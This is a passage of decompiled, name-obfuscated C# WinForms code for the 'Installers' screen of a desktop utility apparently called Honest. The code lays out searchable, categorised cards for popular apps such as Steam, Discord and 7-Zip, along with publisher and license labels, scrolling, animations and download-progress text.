			Control control = _0006_2002.Controls[num];
			if (control != _0003_2002)
			{
				_0006_2002.Controls.Remove(control);
				control.Dispose();
			}
		}
		this.m__0008_2004 = new _0006_2005_2002
		{
			Dock = DockStyle.None,
			BackColor = _0005_0016.m__0008
		};
		_0006_2002.Controls.Add(this.m__0008_2004);
		_0006_2005_2002 obj = new _0006_2005_2002();
		obj.Dock = DockStyle.None;
		obj._0003(158);
		obj.BackColor = _0005_0016.m__0008;
		this.m__0006_2004 = obj;
		_0006_2002.Controls.Add(this.m__0006_2004);
		this.m__0006_2004.BringToFront();
		_0006_2002.SizeChanged += _0008;
		_0002();
		_000F();
		_0006_2005_2002 obj2 = new _0006_2005_2002();
		obj2.BackColor = _0005_0016.m__0008;
		obj2._0008(0);
		obj2._000E(0);
		obj2._0006(this.m__0008_2004._000E().Width);
		obj2._0003(1);
		this.m__000E_2004 = obj2;
		this.m__0008_2004.Controls.Add(this.m__000E_2004);
		if (_0003_2002 != null)
		{
			_0003_2002._0006(4);
			_0003_2002.BorderRadius = 2;
			_0003_2002.FillColor = Color.FromArgb(58, 58, 58);
			_0003_2002.BackColor = _0005_0016.m__0008;
			_0003_2002.Anchor = AnchorStyles.None;
			_0003_2002.MouseDown += _0008;
			_0003_2002.MouseMove += _000E;
			_0003_2002.MouseUp += _0006;
			_0003_2002.BringToFront();
		}
		this.m__0008_2004.SizeChanged += _000E;
		if (_0008_200A == null)
		{
			_0008_200A = new _0005_2004(this);
			Application.AddMessageFilter(_0008_200A);
		}
		_000E_2004();
		ResumeLayout(performLayout: true);
	}

	protected override void OnHandleCreated(EventArgs _0008)
	{
		base.OnHandleCreated(_0008);
		_0006_2004();
		_0003_2006();
		_0003();
	}

	internal new void _0003()
	{
		_000F_2001();
		this.m__0005_2006 = 1f;
		foreach (_000F_2001 item in this.m__0002_2004)
		{
			item._000E();
		}
		this.m__0003_2004?._000E();
		foreach (_0005_2001 item2 in this.m__0005_2004)
		{
			if (_0008(item2))
			{
				this.m__000F_2004.Remove(item2);
				item2._0008(0f, _000E: false);
			}
		}
		_000E_2001();
	}

	private new void _0002()
	{
		if (this.m__0006_2004 != null && this.m__0008_2004 != null)
		{
			int num = Math.Max(0, _0006_2002._000E().Width);
			int num2 = Math.Max(0, _0006_2002._000E().Height);
			int num3 = Math.Min(137, num2);
			this.m__0006_2004._0008(new Rectangle(0, 0, num, num3));
			this.m__0008_2004._0008(new Rectangle(0, num3, num, Math.Max(0, num2 - num3)));
			this.m__0006_2004.BringToFront();
			if (_0003_2002 != null)
			{
				_0003_2002.BringToFront();
			}
			_0005();
		}
	}

	private new void _0005()
	{
		if (_0003_2002 != null && this.m__0008_2004 != null && this.m__000E_2004 != null)
		{
			int num = this.m__0008_2004._000E().Height;
			int num2 = this.m__000E_2004._0003();
			if (num <= 0 || num2 <= num)
			{
				_0003_2002.Visible = false;
				return;
			}
			int num3 = this.m__0008_2004._000E() + 8;
			int num4 = Math.Max(1, num - 16);
			int val = Math.Max(38, (int)Math.Round((double)num4 * ((double)num / (double)num2)));
			val = Math.Min(num4, val);
			int num5 = Math.Max(0, num4 - val);
			double val2 = ((_000F_2006 == 0) ? 0.0 : ((double)(_0003_200A / (float)_000F_2006)));
			val2 = Math.Max(0.0, Math.Min(1.0, val2));
			_0003_2002._0008(new Rectangle(Math.Max(0, _0006_2002._000E().Width - 10), num3 + (int)Math.Round((double)num5 * val2), 4, val));
			_0003_2002.Visible = true;
			_0003_2002.BringToFront();
		}
	}

	private new void _0008(int _0008)
	{
		if (_0003_2002 != null && this.m__0008_2004 != null && this.m__000E_2004 != null)
		{
			int num = this.m__0008_2004._000E() + 8;
			int num2 = Math.Max(1, this.m__0008_2004._000E().Height - 16);
			int num3 = Math.Max(1, num2 - _0003_2002._0003());
			double num4 = (double)(Math.Max(num, Math.Min(num + num3, _0008)) - num) / (double)num3;
			_0006_200A = (float)((double)_000F_2006 * num4);
			_0003_200A = _0006_200A;
			_000E((int)Math.Round(_0003_200A));
			_0005();
		}
	}

	private static void _0008(int _0008, out int _000E, out int _0006)
	{
		_0006 = Math.Max(240, Math.Min(824, _0008 - 96));
		_000E = Math.Max(0, (_0008 - _0006) / 2);
	}

	private void _000F()
	{
		this.m__0006_2004.Controls.Clear();
		_0006_2004_2004 obj = new _0006_2004_2004();
		obj._0008(_0006_2007_2002._0008("Installers", "Instaladores", "Instaladores"));
		obj._000E(_0006_2007_2002._0008("Essential apps, without leaving Honest.", "Programas essenciais, sem sair do Honest.", "Programas esenciales, sin salir de Honest."));
		obj.BackColor = _0005_0016.m__0008;
		_0005_2003 = obj;
		this.m__0006_2004.Controls.Add(_0005_2003);
		_0006_2004 obj2 = new _0006_2004();
		obj2._0008(new Size(260, 36));
		obj2._0008(_0006_2007_2002._0008("Search app", "Buscar aplicativo", "Buscar aplicación"));
		this.m__0003_2004 = obj2;
		this.m__0003_2004._0006(_0006);
		this.m__0003_2004.SizeChanged += _0003;
		this.m__0003_2004._0008(_0002);
		this.m__0006_2004.Controls.Add(this.m__0003_2004);
		List<string> list = new List<string> { _0006_2007_2002._0008("All", "Todos", "Todos") };
		list.AddRange(this.m__0003_2001.Select(_0005_0016._0008._0008._0008));
		_0002_200A = list.ToArray();
		this.m__0002_2004.Clear();
		for (int i = 0; i < _0002_200A.Length; i++)
		{
			_0003 obj3 = new _0003();
			obj3._000E = this;
			obj3._0008 = i;
			_000F_2001 obj4 = new _000F_2001();
			obj4.Text = _0002_200A[i];
			obj4._0008(obj3._0008 == _0005_200A);
			((_0006_200A_2007)obj4)._0008(new Point(0, 100));
			_000F_2001 obj5 = obj4;
			obj5._0006(_0005);
			obj5._0008(obj3._0008);
			this.m__0002_2004.Add(obj5);
			this.m__0006_2004.Controls.Add(obj5);
		}
		this.m__0006_2004.Paint += _0008;
		this.m__0006_2004.SizeChanged += _000F;
		_0008_2001();
		_000E_2001();
	}

	private void _0008_2001()
	{
		_0002 obj = new _0002();
		obj._0008 = this;
		if (this.m__0002_2004.Count == 0)
		{
			return;
		}
		obj._000E = (this.m__0008_2006 ?? string.Empty).Trim();
		int num = 0;
		obj._0006 = 0;
		while (obj._0006 < this.m__0003_2001.Count)
		{
			int num2 = this.m__0003_2001[obj._0006].Item2.Count(obj._0008);
			num += num2;
			if (obj._0006 + 1 < this.m__0002_2004.Count)
			{
				this.m__0002_2004[obj._0006 + 1]._0008(num2);
			}
			obj._0006++;
		}
		this.m__0002_2004[0]._0008(num);
		_000E_2001();
	}

	private static bool _0008(string _0008, (string, string) _000E, string _0006)
	{
		if (_0006.Length != 0 && _000E.Item1.IndexOf(_0006, StringComparison.CurrentCultureIgnoreCase) < 0 && (_000E.Item2 ?? string.Empty).IndexOf(_0006, StringComparison.CurrentCultureIgnoreCase) < 0)
		{
			return _0008.IndexOf(_0006, StringComparison.CurrentCultureIgnoreCase) >= 0;
		}
		return true;
	}

	private void _000E_2001()
	{
		if (this.m__0006_2004 == null || this.m__0003_2004 == null)
		{
			return;
		}
		_0008(this.m__0006_2004._000E().Width, out var num, out var num2);
		float num3 = _0008(this.m__0005_2006);
		int num4 = (int)Math.Round((1f - num3) * 12f);
		if (_0005_2003 != null)
		{
			_0005_2003._0008(num + num4, 20, Math.Max(1, num2 - this.m__0003_2004._0006() - 24), 56);
		}
		((_0002_2005_2002)this.m__0003_2004)._0008(num + num2 - this.m__0003_2004._0006() + (int)Math.Round((1f - num3) * 14f));
		this.m__0003_2004._000E(76 - this.m__0003_2004._0003());
		int num5 = num;
		foreach (_000F_2001 item in this.m__0002_2004)
		{
			((_0006_200A_2007)item)._0008(num5);
			item._000E(100);
			num5 += item._0006() + 22;
		}
		this.m__0006_2004.Invalidate();
	}

	internal void _0006_2001()
	{
		this.m__0005_2006 = 0f;
		for (int i = 0; i < this.m__0002_2004.Count; i++)
		{
			this.m__0002_2004[i]._0008((float)i * 0.018f);
		}
		this.m__0003_2004?._0008();
		_0003_2001();
		_000E_2001();
		_0005_2001();
	}

	private void _0003_2001()
	{
		this.m__000F_2004.Clear();
		for (int i = 0; i < this.m__0005_2004.Count; i++)
		{
			this.m__0005_2004[i]._0008(0f, _000E: true);
			this.m__000F_2004.Add(this.m__0005_2004[i]);
		}
		_0002_2001();
	}

	private bool _0008(_0005_2001 _0008)
	{
		if (this.m__000E_2004 == null || this.m__0008_2004 == null || _0008.IsDisposed)
		{
			return false;
		}
		int num = ((_0006_200A_2007)_0008)._000E() + this.m__000E_2004._000E();
		if (num < this.m__0008_2004._000E().Height)
		{
			return num + _0008._0003() > 0;
		}
		return false;
	}

	private void _0002_2001()
	{
		int num = 0;
		for (int i = 0; i < this.m__0005_2004.Count; i++)
		{
			_0005_2001 obj = this.m__0005_2004[i];
			if (_0008(obj) && this.m__000F_2004.Remove(obj))
			{
				obj._0008(Math.Min((float)num++ * 0.026f, 0.16f), _000E: true);
			}
		}
		if (num > 0)
		{
			_0005_2001();
		}
	}

	private new void _000E(int _0008)
	{
		if (this.m__000E_2004 != null)
		{
			if (this.m__000E_2004._000E() != _0008)
			{
				_000F_200B_200B._0008(this.m__000E_2004, new Rectangle(this.m__000E_2004._0008(), _0008, this.m__000E_2004._0006(), this.m__000E_2004._0003()));
			}
			_0002_2001();
		}
	}

	private void _0005_2001()
	{
		if (!base.IsDisposed && base.IsHandleCreated)
		{
			if (this.m__0003_2006 == null)
			{
				this.m__0003_2006 = _0008;
			}
			if (!this.m__0002_2006)
			{
				this.m__0002_2006 = true;
				_0003_200B_2007._0008(this.m__0003_2006);
			}
		}
	}

	private void _0008(float _0008)
	{
		if (base.IsDisposed)
		{
			_000F_2001();
			return;
		}
		if (_0008 > 0.05f)
		{
			_0008 = 0.05f;
		}
		if (_0008 <= 0f)
		{
			_0008 = 0.008f;
		}
		bool flag = false;
		if (this.m__0005_2006 < 1f)
		{
			this.m__0005_2006 = Math.Min(1f, this.m__0005_2006 + _0008 * 4.2f);
			_000E_2001();
			flag = this.m__0005_2006 < 1f;
		}
		if (this.m__0003_2004 != null && this.m__0003_2004._0008(_0008))
		{
			flag = true;
		}
		for (int i = 0; i < this.m__0002_2004.Count; i++)
		{
			if (this.m__0002_2004[i]._0008(_0008))
			{
				flag = true;
			}
		}
		for (int j = 0; j < this.m__0005_2004.Count; j++)
		{
			if (!this.m__000F_2004.Contains(this.m__0005_2004[j]) && this._0008(this.m__0005_2004[j]) && this.m__0005_2004[j]._0008(_0008))
			{
				flag = true;
			}
		}
		if (!flag)
		{
			_000F_2001();
		}
	}

	private void _000F_2001()
	{
		if (this.m__0002_2006 && this.m__0003_2006 != null)
		{
			this.m__0002_2006 = false;
			_0003_200B_2007._000E(this.m__0003_2006);
		}
	}

	private static bool _0008(ref float _0008, float _000E, float _0006, float _0003)
	{
		float num = 1f - (float)Math.Exp((0f - _0006) * _0003);
		_0008 += (_000E - _0008) * num;
		if (Math.Abs(_000E - _0008) < 0.0015f)
		{
			_0008 = _000E;
			return false;
		}
		return true;
	}

	private static float _0008(float _0008)
	{
		_0008 = Math.Max(0f, Math.Min(1f, _0008));
		float num = 1f - _0008;
		return 1f - num * num * num;
	}

	private static Color _0008(Color _0008, Color _000E, float _0006)
	{
		_0006 = Math.Max(0f, Math.Min(1f, _0006));
		return Color.FromArgb((int)Math.Round((float)(int)_0008.A + (float)(_000E.A - _0008.A) * _0006), (int)Math.Round((float)(int)_0008.R + (float)(_000E.R - _0008.R) * _0006), (int)Math.Round((float)(int)_0008.G + (float)(_000E.G - _0008.G) * _0006), (int)Math.Round((float)(int)_0008.B + (float)(_000E.B - _0008.B) * _0006));
	}

	private static Color _0008(Color _0008, int _000E)
	{
		return Color.FromArgb(Math.Max(0, Math.Min(255, _000E)), _0008.R, _0008.G, _0008.B);
	}

	private void _0008_2004()
	{
		_0006_200A = 0f;
		_0003_200A = 0f;
		_000E(0);
	}

	private void _000E_2004()
	{
		_0005 obj = new _0005();
		obj._000E = this;
		if (this.m__000E_2004 == null)
		{
			return;
		}
		this.m__000E_2004.SuspendLayout();
		for (int num = this.m__000E_2004.Controls.Count - 1; num >= 0; num--)
		{
			Control control = this.m__000E_2004.Controls[num];
			this.m__000E_2004.Controls.RemoveAt(num);
			control.Dispose();
		}
		this.m__0005_2004.Clear();
		this.m__000F_2004.Clear();
		obj._0008 = (this.m__0008_2006 ?? string.Empty).Trim();
		int num2 = 24;
		int num3 = 0;
		_0008(this.m__000E_2004._0006(), out var num4, out var num5);
		for (int i = 0; i < this.m__0003_2001.Count; i++)
		{
			_000F obj2 = new _000F();
			obj2._000E = obj;
			if (_0005_200A != 0 && _0005_200A - 1 != i)
			{
				continue;
			}
			obj2._0008 = this.m__0003_2001[i];
			(string, string)[] array = obj2._0008.Item2.Where(obj2._0008).ToArray();
			if (array.Length == 0)
			{
				continue;
			}
			_0003_2004 obj3 = new _0003_2004();
			obj3.Text = obj2._0008.Item1.ToUpperInvariant();
			obj3._0008(array.Length.ToString());
			obj3.BackColor = _0005_0016.m__0008;
			obj3.Tag = "minimal-section";
			_0003_2004 obj4 = obj3;
			obj4._0008(num4, num2, num5, 16);
			this.m__000E_2004.Controls.Add(obj4);
			num2 += 20;
			(string, string)[] array2 = array;
			for (int j = 0; j < array2.Length; j++)
			{
				(string, string) tuple = array2[j];
				_0008_2001 obj5 = new _0008_2001();
				obj5._000E = obj2;
				_0005_2001 obj6 = new _0005_2001();
				obj6._0008(tuple.Item1);
				obj6._000E(tuple.Item2);
				obj6._0008(_0005_2003_2002._0008(tuple.Item1));
				obj6._0006(_0006_2007_2002._0008("Install", "Instalar", "Instalar"));
				((_0006_200A_2007)obj6)._0008(new Point(num4, num2));
				obj6._0008(new Size(num5, 58));
				obj5._0008 = obj6;
				if (_000F_2003.TryGetValue(tuple.Item1, out var value))
				{
					obj5._0008._0008(value);
				}
				obj5._0008._0006(obj5._000E._000E._0008);
				obj5._0008._0008(obj5._0008);
				this.m__0005_2004.Add(obj5._0008);
				this.m__000E_2004.Controls.Add(obj5._0008);
				num2 += obj5._0008._0003();
				num3++;
			}
			num2 += 24;
		}
		if (num3 == 0)
		{
			_000E_2005_2002 obj7 = new _000E_2005_2002();
			obj7.Text = _0006_2007_2002._0008("No apps found", "Nenhum aplicativo encontrado", "No se encontraron aplicaciones");
			obj7._0008(_0006_2006_200B._0008(15f, (_000F_0010)500));
			obj7.ForeColor = _0005_0016.m__0008_2001;
			obj7.BackColor = Color.Transparent;
			obj7.AutoSize = true;
			obj7._0008(new Point(num4, 32));
			obj7.Tag = "minimal-empty";
			_000E_2005_2002 value2 = obj7;
			_000E_2005_2002 obj8 = new _000E_2005_2002();
			obj8.Text = _0006_2007_2002._0008("Try another name or category.", "Tente outro nome ou categoria.", "Prueba otro nombre o categoría.");
			obj8._0008(_0006_2006_200B._0008(12f, (_000F_0010)400));
			obj8.ForeColor = _0005_0016.m__000E_2001;
			obj8.BackColor = Color.Transparent;
			obj8.AutoSize = true;
			obj8._0008(new Point(num4, 61));
			obj8.Tag = "minimal-empty";
			_000E_2005_2002 value3 = obj8;
			this.m__000E_2004.Controls.Add(value2);
			this.m__000E_2004.Controls.Add(value3);
			num2 = 112;
		}
		this.m__000E_2004._0003(Math.Max(1, num2 + 16));
		_0006_2004();
		this.m__000E_2004.ResumeLayout(performLayout: true);
		_0003_2006();
		_0008_2001();
		_0003_2001();
	}

	private void _0006_2004()
	{
		if (this.m__000E_2004 == null || this.m__0008_2004 == null)
		{
			return;
		}
		int num = this.m__0008_2004._000E().Width;
		if (num < 120)
		{
			return;
		}
		this.m__000E_2004._0008(0);
		this.m__000E_2004._0006(num);
		_0008(num, out var num2, out var num3);
		foreach (Control control in this.m__000E_2004.Controls)
		{
			if (control is _0005_2001 obj)
			{
				((_0006_200A_2007)obj)._0008(num2);
				obj._0006(num3);
				continue;
			}
			string text = control.Tag as string;
			if (text == "minimal-section")
			{
				if (control is _0003_2004 obj2)
				{
					obj2._0008(num2);
					obj2._0006(num3);
				}
			}
			else if (text == "minimal-empty" && control is _000E_2005_2002 obj3)
			{
				obj3._0008(num2);
			}
		}
	}

	private void _0008(string _0008, _0008_0003 _000E, float _0006, string _0003)
	{
		_000E_2001 obj = new _000E_2001();
		obj._0008 = this;
		obj._000E = _0008;
		obj._0006 = _000E;
		obj._0003 = _0006;
		obj._0002 = _0003;
		if (base.IsDisposed)
		{
			return;
		}
		if (base.InvokeRequired)
		{
			try
			{
				BeginInvoke(new Action(obj._0008));
				return;
			}
			catch
			{
				return;
			}
		}
		if (!_000F_2003.TryGetValue(obj._000E, out var value))
		{
			value = new _000E_2004();
			_000F_2003[obj._000E] = value;
		}
		value._0008 = obj._0006;
		value._000E = Math.Max(0f, Math.Min(1f, obj._0003));
		value._0006 = obj._0002 ?? string.Empty;
		foreach (_0005_2001 item in this.m__0005_2004)
		{
			if (item._0008() == obj._000E)
			{
				item._0008(value);
			}
		}
		if (obj._0006 == (_0008_0003)2)
		{
			_0006_2001 obj3 = new _0006_2001();
			obj3._000E = obj;
			obj3._0008 = new System.Windows.Forms.Timer
			{
				Interval = 8000
			};
			obj3._0008.Tick += obj3._0008;
			obj3._0008.Start();
		}
	}

	private static string _0008(float _0008, string _000E)
	{
		if (!string.IsNullOrEmpty(_000E))
		{
			return _000E;
		}
		if (_0008 >= 0.9f)
		{
			return _0006_2007_2002._0008("Opening installer…", "Abrindo instalador…", "Abriendo instalador…");
		}
		return _0006_2007_2002._0008("Downloading", "Baixando", "Descargando") + " " + (int)Math.Round(_0008 * 100f) + "%";
	}

	private void _0003_2004()
	{
		SuspendLayout();
		BackColor = _0005_0016.m__0008;
		_000E_2002.BackColor = _0005_0016.m__0008;
		_000E_2002.Dock = DockStyle.Fill;
		_000E_2002._0008(new Padding(0));
		_0006_2002.BackColor = _0005_0016.m__0008;
		_0006_2002.Dock = DockStyle.Fill;
		_0006_2002._0008(new Padding(0));
		_0006_2002.AutoScroll = false;
		if (_0003_2002 != null)
		{
			_0003_2002.Visible = false;
		}
		for (int num = _0006_2002.Controls.Count - 1; num >= 0; num--)
		{
			Control control = _0006_2002.Controls[num];
			if (control != _0003_2002)
			{
				_0006_2002.Controls.Remove(control);
				control.Dispose();
			}
		}
		_0006_2005_2002 obj = new _0006_2005_2002();
		obj.Dock = DockStyle.Right;
		obj._0006(340);
		obj.BackColor = _0005_0016.m__000E;
		obj._0008(new Padding(24, 22, 24, 20));
		this.m__0002_2001 = obj;
		this.m__0002_2001.Paint += _000E;
		_0005_2004();
		_0006_2002.Controls.Add(this.m__0002_2001);
		this.m__0005_2001 = new _0006_2005_2002
		{
			Dock = DockStyle.Fill,
			BackColor = _0005_0016.m__0008
		};
		_0006_2002.Controls.Add(this.m__0005_2001);
		this.m__0008_2004 = new _0006_2005_2002
		{
			Dock = DockStyle.Fill,
			BackColor = _0005_0016.m__0008
		};
		this.m__0005_2001.Controls.Add(this.m__0008_2004);
		_0006_2005_2002 obj2 = new _0006_2005_2002();
		obj2.Dock = DockStyle.Top;
		obj2._0003(54);
		obj2.BackColor = _0005_0016.m__0008;
		this.m__000F_2001 = obj2;
		this.m__000F_2001.Paint += _0006;
		this.m__0005_2001.Controls.Add(this.m__000F_2001);
		_0002_2004();
		_0006_2005_2002 obj3 = new _0006_2005_2002();
		obj3.BackColor = _0005_0016.m__0008;
		obj3._0008(0);
		obj3._000E(0);
		this.m__000E_2004 = obj3;
		this.m__0008_2004.Controls.Add(this.m__000E_2004);
		this.m__0008_2004.SizeChanged += _0008_2001;
		_0008_200A = new _0005_2004(this);
		Application.AddMessageFilter(_0008_200A);
		_000F_2004();
		if (_0008_2008.Count > 0)
		{
			_0006(0);
		}
		try
		{
			BeginInvoke(new Action(_0005_2006));
		}
		catch
		{
		}
		ResumeLayout(performLayout: true);
	}

	private void _0002_2004()
	{
		List<string> list = new List<string> { _0006_2007_2002._0008("All", "Todos", "Todos") };
		list.AddRange(this.m__0003_2001.Select(_0005_0016._0008._0008._000E));
		_0002_200A = list.ToArray();
		foreach (_0008_2004 item in _000F_200A)
		{
			this.m__000F_2001.Controls.Remove(item);
			item.Dispose();
		}
		_000F_200A.Clear();
		int num = 22;
		int num2 = 14;
		for (int i = 0; i < _0002_200A.Length; i++)
		{
			_0003_2001 obj = new _0003_2001();
			obj._000E = this;
			obj._0008 = i;
			_0008_2004 obj2 = new _0008_2004();
			obj2.Text = _0002_200A[i];
			((_0006_200A_2007)obj2)._0008(new Point(num, num2));
			obj2._0006(obj._0008 == _0005_200A);
			obj2._0008(_0008: true);
			_0008_2004 obj3 = obj2;
			obj3._0008(obj._0008);
			_000F_200A.Add(obj3);
			this.m__000F_2001.Controls.Add(obj3);
			num += ((_0006_200A_2007)obj3)._0006() + 6;
		}
	}

	private void _0005_2004()
	{
		this.m__0002_2001.Controls.Clear();
		_0006_2008 = new PictureBox
		{
			Size = new Size(56, 56),
			Location = new Point(24, 22),
			SizeMode = PictureBoxSizeMode.Zoom,
			BackColor = _0005_0016.m__000E
		};
		this.m__0002_2001.Controls.Add(_0006_2008);
		_000E_2005_2002 obj = new _000E_2005_2002();
		obj._0008(_0006_2006_200B._0008(15f, (_000F_0010)600));
		obj.ForeColor = _0005_0016.m__0008_2001;
		obj.BackColor = Color.Transparent;
		obj.AutoSize = false;
		obj._0008(new Point(94, 24));
		obj._0008(new Size(this.m__0002_2001._0006() - 118, 22));
		obj.Text = "—";
		_0003_2008 = obj;
		this.m__0002_2001.Controls.Add(_0003_2008);
		_000E_2005_2002 obj2 = new _000E_2005_2002();
		obj2._0008(_0006_2006_200B._0008(11.5f, (_000F_0010)400));
		obj2.ForeColor = _0005_0016.m__000E_2001;
		obj2.BackColor = Color.Transparent;
		obj2.AutoSize = false;
		obj2._0008(new Point(94, 48));
		obj2._0008(new Size(this.m__0002_2001._0006() - 118, 18));
		obj2.Text = string.Empty;
		_0002_2008 = obj2;
		this.m__0002_2001.Controls.Add(_0002_2008);
		_000E_2005_2002 obj3 = new _000E_2005_2002();
		obj3._0008(_0006_2006_200B._0008(12f, (_000F_0010)400));
		obj3.ForeColor = _0005_0016.m__000E_2001;
		obj3.BackColor = Color.Transparent;
		obj3._0008(new Point(24, 100));
		obj3.AutoSize = false;
		obj3._0008(new Size(this.m__0002_2001._0006() - 48, 68));
		obj3.Text = string.Empty;
		_0005_2008 = obj3;
		this.m__0002_2001.Controls.Add(_0005_2008);
		int num = 186;
		int num2 = (this.m__0002_2001._0006() - 48 - 8) / 2;
		_000F_2008 = _0008(24, num, num2, _0006_2007_2002._0008("SIZE", "TAMANHO", "TAMAÑO"), "—");
		_0008_2003 = _0008(24 + num2 + 8, num, num2, _0006_2007_2002._0008("INSTALL", "INSTALAÇÃO", "INSTALACIÓN"), "~30s");
		_000E_2003 = _0008(24, num + 52, num2, _0006_2007_2002._0008("LICENSE", "LICENÇA", "LICENCIA"), "Freeware");
		_0006_2003 = _0008(24 + num2 + 8, num + 52, num2, "PUBLISHER", "—");
		this.m__0002_2001.Controls.Add(_000F_2008);
		this.m__0002_2001.Controls.Add(_0008_2003);
		this.m__0002_2001.Controls.Add(_000E_2003);
		this.m__0002_2001.Controls.Add(_0006_2003);
		_0008_2004 obj4 = new _0008_2004();
		obj4.Text = _0006_2007_2002._0008("Install", "Instalar", "Instalar");
		((_0006_200A_2007)obj4)._0008(new Point(24, num + 120));
		obj4._0008(new Size(this.m__0002_2001._0006() - 48, 42));
		obj4._0008(_0008: false);
		obj4._000E(_0008: true);
		obj4.Cursor = Cursors.Hand;
		obj4._0008(13.5f);
		_0003_2003 = obj4;
		_0003_2003._0008(_000E_2001);
		this.m__0002_2001.Controls.Add(_0003_2003);
		this.m__0002_2001.SizeChanged += _0006_2001;
	}

	private _0006_2005_2002 _0008(int _0008, int _000E, int _0006, string _0003, string _0002)
	{
		_0002_2001 obj = new _0002_2001();
		_0006_2005_2002 obj2 = new _0006_2005_2002();
		obj2._0008(new Point(_0008, _000E));
		obj2._0008(new Size(_0006, 44));
		obj2.BackColor = _0005_0016.m__0006;
		obj._0008 = obj2;
		obj._0008.Paint += obj._0008;
		_000E_2005_2002 obj3 = new _000E_2005_2002();
		obj3.Text = _0003;
		obj3._0008(_0006_2006_200B._0008(9.5f, (_000F_0010)500));
		obj3.ForeColor = _0005_0016.m__0006_2001;
		obj3.BackColor = Color.Transparent;
		obj3._0008(new Point(10, 5));
		obj3.AutoSize = true;
		_000E_2005_2002 value = obj3;
		_000E_2005_2002 obj4 = new _000E_2005_2002();
		obj4.Text = _0002;
		obj4._0008(_0006_2006_200B._0008(12.5f, (_000F_0010)600));
		obj4.ForeColor = _0005_0016.m__0008_2001;
		obj4.BackColor = Color.Transparent;
		obj4._0008(new Point(10, 22));
		obj4.AutoSize = true;
		obj4.Tag = "value";
		_000E_2005_2002 value2 = obj4;
		obj._0008.Controls.Add(value);
		obj._0008.Controls.Add(value2);
		return obj._0008;
	}

	private static void _0008(_0006_2005_2002 _0008, string _000E)
	{
		foreach (Control control in _0008.Controls)
		{
			if (control is _000E_2005_2002 obj && obj.Tag as string == "value")
			{
				obj.Text = (string.IsNullOrEmpty(_000E) ? "—" : _000E);
				break;
			}
		}
	}

	private void _000F_2004()
	{
		this.m__000E_2004.SuspendLayout();
		for (int num = _0008_2008.Count - 1; num >= 0; num--)
		{
			this.m__000E_2004.Controls.Remove(_0008_2008[num]);
			_0008_2008[num].Dispose();
		}
		_0008_2008.Clear();
		_000E_2008 = -1;
		for (int i = 0; i < this.m__0003_2001.Count; i++)
		{
			if (_0005_200A == 0 || _0005_200A - 1 == i)
			{
				(string, (string, string)[]) tuple = this.m__0003_2001[i];
				string item = tuple.Item1;
				(string, string)[] item2 = tuple.Item2;
				for (int j = 0; j < item2.Length; j++)
				{
					(string, string) tuple2 = item2[j];
					_000E obj = new _000E();
					obj._000E = this;
					_0002_2004 obj2 = new _0002_2004();
					obj2._0008(tuple2.Item1, tuple2.Item2, item, _0005_2003_2002._0008(tuple2.Item1));
					obj._0008 = _0008_2008.Count;
					obj2._0008(obj._0008);
					_0008_2008.Add(obj2);
					this.m__000E_2004.Controls.Add(obj2);
				}
			}
		}
		_0008_2006();
		this.m__000E_2004.ResumeLayout();
	}

	private void _0008_2006()
	{
		if (this.m__000E_2004 == null || this.m__0008_2004 == null)
		{
			return;
		}
		int num = this.m__0008_2004._000E().Width;
		if (num >= 40)
		{
			int num2 = 22;
			int num3 = Math.Max(300, num - num2 * 2);
			int num4 = Math.Max(3, (num3 + 8) / 146);
			int num5 = num4 * 138 + (num4 - 1) * 8;
			int num6 = num2 + Math.Max(0, (num3 - num5) / 2);
			this.m__000E_2004._0008(0);
			this.m__000E_2004._0006(num);
			int num7 = 22;
			for (int i = 0; i < _0008_2008.Count; i++)
			{
				int num8 = i % num4;
				int num9 = i / num4;
				_0008_2008[i]._0008(new Size(138, 118));
				((_0006_200A_2007)_0008_2008[i])._0008(new Point(num6 + num8 * 146, num7 + num9 * 126));
			}
			int num10 = (_0008_2008.Count + num4 - 1) / num4;
			int num11 = num7 + num10 * 118 + Math.Max(0, num10 - 1) * 8 + 22;
			this.m__000E_2004._0003(num11);
		}
	}

	private new void _0006(int _0008)
	{
		if (_0008 >= 0 && _0008 < _0008_2008.Count)
		{
			if (_000E_2008 >= 0 && _000E_2008 < _0008_2008.Count)
			{
				_0008_2008[_000E_2008]._0008(_0008: false);
			}
			_000E_2008 = _0008;
			_0008_2008[_0008]._0008(_0008: true);
			_0002_2004 obj = _0008_2008[_0008];
			_0006_2008.Image = obj._0008();
			_0003_2008.Text = obj._0008();
			_0002_2008.Text = _0005_0016._0008(obj._0006());
			_0005_2008.Text = obj._000E() ?? string.Empty;
			_0008_2002_2002 obj2 = _000F_2003_2002._0008(obj._0008().ToLowerInvariant());
			_0005_0016._0008(_000F_2008, _0005_0016._0008(obj2));
			_0005_0016._0008(_000E_2003, _000E(obj._0008()));
			_0005_0016._0008(_0006_2003, _0006(obj._0008()));
			_0003_2003.Text = string.Format(_0006_2007_2002._0008("Install {0}", "Instalar {0}", "Instalar {0}"), obj._0008());
			_0003_2003.Invalidate();
		}
	}

	private static string _0008(_0008_2002_2002 _0008)
	{
		return "—";
	}

	private static string _000E(string _0008)
	{
		switch (_0008)
		{
		case "Visual Studio":
		case "MSI Afterburner":
		case "Revo Uninstaller":
		case "StartAllBack":
		case "Geek":
			return "Free / Paid";
		default:
			return "Freeware";
		}
	}

	private static string _0006(string _0008)
	{
		switch (_0008)
		{
		case "Steam":
			return "Valve";
		case "Epic Games":
			return "Epic Games";
		case "EA App":
			return "Electronic Arts";
		case "Rockstar":
			return "Rockstar Games";
		case "Ubisoft Connect":
			return "Ubisoft";
		case "FiveM":
			return "Cfx.re";
		case "Discord":
			return "Discord Inc.";
		case "Google Chrome":
			return "Google";
		case "VS Code":
		case "Visual Studio":
		case "Microsoft Edge":
			return "Microsoft";
		case "Brave":
			return "Brave Software";
		case "OBS Studio":
			return "OBS Project";
		case "Spotify":
			return "Spotify AB";
		case "VLC Player":
			return "VideoLAN";
		case "qBittorrent":
			return "qBittorrent";
		case "MSI Afterburner":
			return "MSI";
		case "CPU-Z":
		case "HWMonitor":
			return "CPUID";
		case "HWiNFO":
			return "REALiX";
		case "GPU-Z":
			return "TechPowerUp";
		case "CapFrameX":
			return "CX-Team";
		case "LatencyMon":
			return "Resplendence";
		case "OCCT":
			return "OCBASE";
		case "Prime95":
			return "GIMPS";
		case "7-Zip":
			return "Igor Pavlov";
		case "Notepad++":
			return "Don Ho";
		case "Everything":
			return "voidtools";
		case "Autorun":
		case "Process Explorer":
			return "Sysinternals";
		case "Open Shell":
			return "Open-Shell";
		case "Revo Uninstaller":
			return "VS Revo Group";
		case "StartAllBack":
			return "StartIsBack++";
		case "Unlocker":
			return "IObit";
		case "Geek":
			return "Geek Software";
